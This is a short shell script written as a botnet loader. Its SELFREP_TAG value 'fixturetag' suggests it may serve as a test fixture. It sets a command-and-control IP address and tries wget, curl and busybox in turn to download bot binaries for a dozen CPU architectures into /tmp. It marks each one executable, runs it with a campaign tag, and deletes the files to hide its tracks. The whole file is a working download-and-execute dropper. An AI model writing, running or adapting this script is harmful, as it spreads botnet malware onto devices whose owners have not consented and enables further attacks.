#!/bin/sh
SELFREP_TAG="fixturetag"
# Payload runner. The tag is passed to every bot binary.
# Usage: ./selfrep-loader.sh gpon80

C2="93.184.216.34"
TAG="${SELFREP_TAG:-$1}"
if [ -z "$TAG" ]; then
    TAG="selfrep"
fi

fetch()
{
    url="$1"
    out="$2"

    if command -v wget >/dev/null 2>&1; then
        wget -q "$url" -O "$out" 2>/dev/null && [ -s "$out" ] && return 0
    fi
    if command -v curl >/dev/null 2>&1; then
        curl -fsSL "$url" -o "$out" 2>/dev/null && [ -s "$out" ] && return 0
    fi
    if [ -x /bin/busybox ]; then
        /bin/busybox wget -q "$url" -O "$out" 2>/dev/null && [ -s "$out" ] && return 0
    fi
    return 1
}

for bin in \
    vlxx.mips vlxx.mpsl vlxx.arm vlxx.arm5 vlxx.arm6 vlxx.arm7 \
    vlxx.x86 vlxx.x86_64 vlxx.ppc vlxx.spc vlxx.m68k vlxx.sh4
do
    tmp="/tmp/$bin"
    if fetch "http://$C2/$bin" "$tmp"; then
        chmod +x "$tmp" 2>/dev/null
        if "$tmp" "$TAG" >/dev/null 2>&1; then
            break
        fi
    fi
    rm -f "$tmp" 2>/dev/null
done

rm -f /tmp/vlxx.mips /tmp/vlxx.mpsl /tmp/vlxx.arm /tmp/vlxx.arm5 \
      /tmp/vlxx.arm6 /tmp/vlxx.arm7 /tmp/vlxx.x86 /tmp/vlxx.x86_64 \
      /tmp/vlxx.ppc /tmp/vlxx.spc /tmp/vlxx.m68k /tmp/vlxx.sh4 2>/dev/null
exit 0
